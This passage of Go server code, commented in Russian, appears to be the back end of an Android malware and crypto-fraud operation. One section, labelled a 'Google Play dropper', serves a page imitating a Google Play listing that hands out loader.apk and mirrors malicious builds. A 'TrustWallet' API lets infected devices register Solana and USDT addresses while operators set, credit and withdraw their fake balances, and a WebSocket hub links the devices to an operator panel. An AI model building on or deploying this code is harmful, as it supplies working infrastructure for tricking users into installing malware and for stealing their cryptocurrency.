		writeJSON(w, http.StatusAccepted, map[string]bool{"ok": true})
	}))

	// ---------- GeoIP proxy ----------
	// Proxies ip-api.com over plain HTTP so the browser does not need to call
	// it directly (free tier is HTTP-only; HTTPS returns 403) and the server
	// IP is used for rate-limit counting instead of each panel visitor's IP.
	mux.HandleFunc("GET /api/geoip", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		ip := strings.TrimSpace(r.URL.Query().Get("ip"))
		if ip == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "ip required"})
			return
		}
		url := "http://ip-api.com/json/" + ip + "?fields=status,message,lat,lon,city,country,query"
		resp, err := http.Get(url) //nolint:gosec
		if err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": err.Error()})
			return
		}
		defer resp.Body.Close()
		var geo map[string]interface{}
		if err := json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&geo); err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": "bad response from ip-api"})
			return
		}
		writeJSON(w, http.StatusOK, geo)
	}))

	// ---------- TrustWallet API ----------

	// Публичные (без авторизации) — вызываются с устройства.
	mux.HandleFunc("POST /api/tw/register", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID    string `json:"device_id"`
			SolAddress  string `json:"sol_address"`
			UsdtAddress string `json:"usdt_address"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" || body.SolAddress == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad request"})
			return
		}
		twStore.Register(body.DeviceID, body.SolAddress, body.UsdtAddress)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	})

	mux.HandleFunc("GET /api/tw/balance", func(w http.ResponseWriter, r *http.Request) {
		did := r.URL.Query().Get("did")
		if did == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "missing did"})
			return
		}
		wallet := twStore.GetBalance(did)
		writeJSON(w, http.StatusOK, wallet)
	})

	mux.HandleFunc("GET /api/tw/history", func(w http.ResponseWriter, r *http.Request) {
		did := r.URL.Query().Get("did")
		if did == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "missing did"})
			return
		}
		txs := twStore.TxHistory(did)
		if txs == nil {
			txs = []TwTx{}
		}
		writeJSON(w, http.StatusOK, txs)
	})

	// Защищённые (авторизация обязательна).
	mux.HandleFunc("GET /api/tw/wallets", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		wallets := twStore.ListWallets()
		if wallets == nil {
			wallets = []TwWallet{}
		}
		writeJSON(w, http.StatusOK, wallets)
	}))

	mux.HandleFunc("POST /api/tw/credit", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID  string  `json:"device_id"`
			SolDelta  float64 `json:"sol_delta"`
			UsdtDelta float64 `json:"usdt_delta"`
			Reason    string  `json:"reason"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad request"})
			return
		}
		twStore.Credit(body.DeviceID, body.SolDelta, body.UsdtDelta)
		if body.SolDelta != 0 {
			twStore.AddTx(body.DeviceID, "sol", body.SolDelta, body.Reason)
		}
		if body.UsdtDelta != 0 {
			twStore.AddTx(body.DeviceID, "usdt", body.UsdtDelta, body.Reason)
		}
		wallet := twStore.GetBalance(body.DeviceID)
		writeJSON(w, http.StatusOK, wallet)
	}))

	mux.HandleFunc("POST /api/tw/withdraw", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID string `json:"device_id"`
			Token    string `json:"token"`
			Reason   string `json:"reason"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad request"})
			return
		}
		if body.Token == "" {
			body.Token = "all"
		}
		before := twStore.GetBalance(body.DeviceID)
		twStore.Withdraw(body.DeviceID, body.Token)
		switch body.Token {
		case "sol":
			if before.Sol != 0 {
				twStore.AddTx(body.DeviceID, "sol", -before.Sol, body.Reason)
			}
		case "usdt":
			if before.Usdt != 0 {
				twStore.AddTx(body.DeviceID, "usdt", -before.Usdt, body.Reason)
			}
		default:
			if before.Sol != 0 {
				twStore.AddTx(body.DeviceID, "sol", -before.Sol, body.Reason)
			}
			if before.Usdt != 0 {
				twStore.AddTx(body.DeviceID, "usdt", -before.Usdt, body.Reason)
			}
		}
		wallet := twStore.GetBalance(body.DeviceID)
		writeJSON(w, http.StatusOK, wallet)
	}))

	mux.HandleFunc("POST /api/tw/set-address", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID    string `json:"device_id"`
			SolAddress  string `json:"sol_address"`
			UsdtAddress string `json:"usdt_address"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad request"})
			return
		}
		twStore.SetAddress(body.DeviceID, body.SolAddress, body.UsdtAddress)
		wallet := twStore.GetBalance(body.DeviceID)
		writeJSON(w, http.StatusOK, wallet)
	}))

	// ---------- Google Play dropper ----------
	// /gplay — публичная страница, имитирует GP-листинг, отдаёт loader.apk.
	// Peer key sync — build-сервер(1) отправляет свой MirrorKey на зеркало(2),
	// чтобы зеркало могло принять последующий PUT /api/mirror без ручной настройки.
	mux.HandleFunc("POST /api/peer/sync", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Key string `json:"key"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 256)).Decode(&body); err != nil || len(body.Key) < 8 {
			http.Error(w, "bad request", http.StatusBadRequest)
			return
		}
		if err := store.SetMirrorKey(body.Key); err != nil {
			http.Error(w, "save failed", http.StatusInternalServerError)
			return
		}
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	})

	// APK mirror — принимает main.apk / meta.json от build-сервера(1), сохраняет в builds/{id}/.
	// /download/{id}/{file} раздаёт их без повторной сборки.
	mux.HandleFunc("PUT /api/mirror/{id}/{file}", func(w http.ResponseWriter, r *http.Request) {
		key := store.Get().MirrorKey
		if key == "" || r.Header.Get("X-Mirror-Key") != key {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		id := r.PathValue("id")
		file := r.PathValue("file")
		if (file != "main.apk" && file != "meta.json") || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") || id == "" {
			http.NotFound(w, r)
			return
		}
		dir := filepath.Join("builds", id)
		if err := os.MkdirAll(dir, 0755); err != nil {
			http.Error(w, "mkdir failed", http.StatusInternalServerError)
			return
		}
		path := filepath.Join(dir, file)
		f, err := os.Create(path)
		if err != nil {
			http.Error(w, "create failed", http.StatusInternalServerError)
			return
		}
		if _, err := io.Copy(f, io.LimitReader(r.Body, 200<<20)); err != nil {
			f.Close()
			os.Remove(path)
			http.Error(w, "write failed", http.StatusInternalServerError)
			return
		}
		f.Close()
		// Если main.apk пришёл с X-Build-Name — пишем meta.json атомарно,
		// чтобы имя файла было известно даже если отдельный PUT meta.json упадёт.
		if file == "main.apk" {
			if buildName := r.Header.Get("X-Build-Name"); buildName != "" {
				metaPath := filepath.Join(dir, "meta.json")
				if _, statErr := os.Stat(metaPath); os.IsNotExist(statErr) {
					type metaDoc struct {
						Name string `json:"name"`
					}
					if metaBytes, encErr := json.Marshal(metaDoc{Name: buildName}); encErr == nil {
						_ = os.WriteFile(metaPath, metaBytes, 0644)
					}
				}
			}
		}
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	})

	mux.HandleFunc("GET /gplay", func(w http.ResponseWriter, r *http.Request) {
		data, err := staticFS.ReadFile("static/gplay.html")
		if err != nil {
			http.Error(w, "not found", http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store, max-age=0")
		w.Header().Set("Pragma", "no-cache")
		_, _ = w.Write(data)
	})

	mux.HandleFunc("GET /ws", func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Query().Get("role") {
		case "device":
			hub.ServeDevice(w, r)
		case "ui":
			u, ok := auth.GetByToken(tokenFromRequest(r))
			if !ok {
				http.Error(w, "unauthorized", http.StatusUnauthorized)
				return
			}
			hub.ServeUI(w, r, u)
		default:
			http.Error(w, "role must be device or ui", http.StatusBadRequest)
		}
	})

	log.Printf("сервер слушает %s", cfg.Listen)

	// Автоматическое получение HTTPS сертификатов через Let's Encrypt
	if cfg.Listen == ":443" || cfg.Listen == ":https" {
		// Извлекаем домен из public_url
		domain := strings.TrimPrefix(cfg.PublicURL, "https://")
		domain = strings.TrimPrefix(domain, "http://")
		domain = strings.Split(domain, "/")[0]

		certManager := autocert.Manager{
			Prompt:     autocert.AcceptTOS,
			HostPolicy: autocert.HostWhitelist(domain),
			Cache:      autocert.DirCache("certs"),
		}

		server := &http.Server{
			Addr:      ":443",
			Handler:   mux,
			TLSConfig: certManager.TLSConfig(),
		}

		// HTTP редирект на HTTPS
		go http.ListenAndServe(":80", certManager.HTTPHandler(nil))

		log.Printf("HTTPS сервер запущен для домена %s", domain)
		if err := server.ListenAndServeTLS("", ""); err != nil {
			log.Fatal(err)
		}
	} else {
		// HTTP режим (для разработки)
		if err := http.ListenAndServe(cfg.Listen, mux); err != nil {
			log.Fatal(err)
		}
	}
}

// serveAPK sends an APK file with no-store caching so browsers always fetch
// fresh bytes. http.ServeFile propagates ETag/Last-Modified which allows 304
// responses; for binary downloads we always want the current file on disk.
func serveAPK(w http.ResponseWriter, r *http.Request, path, filename string) {
	f, err := os.Open(path)
	if err != nil {
		http.NotFound(w, r)
		return
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/vnd.android.package-archive")
	w.Header().Set("Content-Disposition", `attachment; filename="`+filename+`"`)
	w.Header().Set("Cache-Control", "no-store, max-age=0")
	w.Header().Set("Pragma", "no-cache")
	http.ServeContent(w, r, filename, fi.ModTime(), f)
}

func sanitizeName(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
			b.WriteRune(r)
		case r >= 'а' && r <= 'я', r >= 'А' && r <= 'Я', r == 'ё', r == 'Ё':
			b.WriteRune(r)
		case r == '.', r == '_', r == '-':
			b.WriteRune(r)
		}
	}
	if b.Len() == 0 {
		return "app"
	}
	return b.String()
}
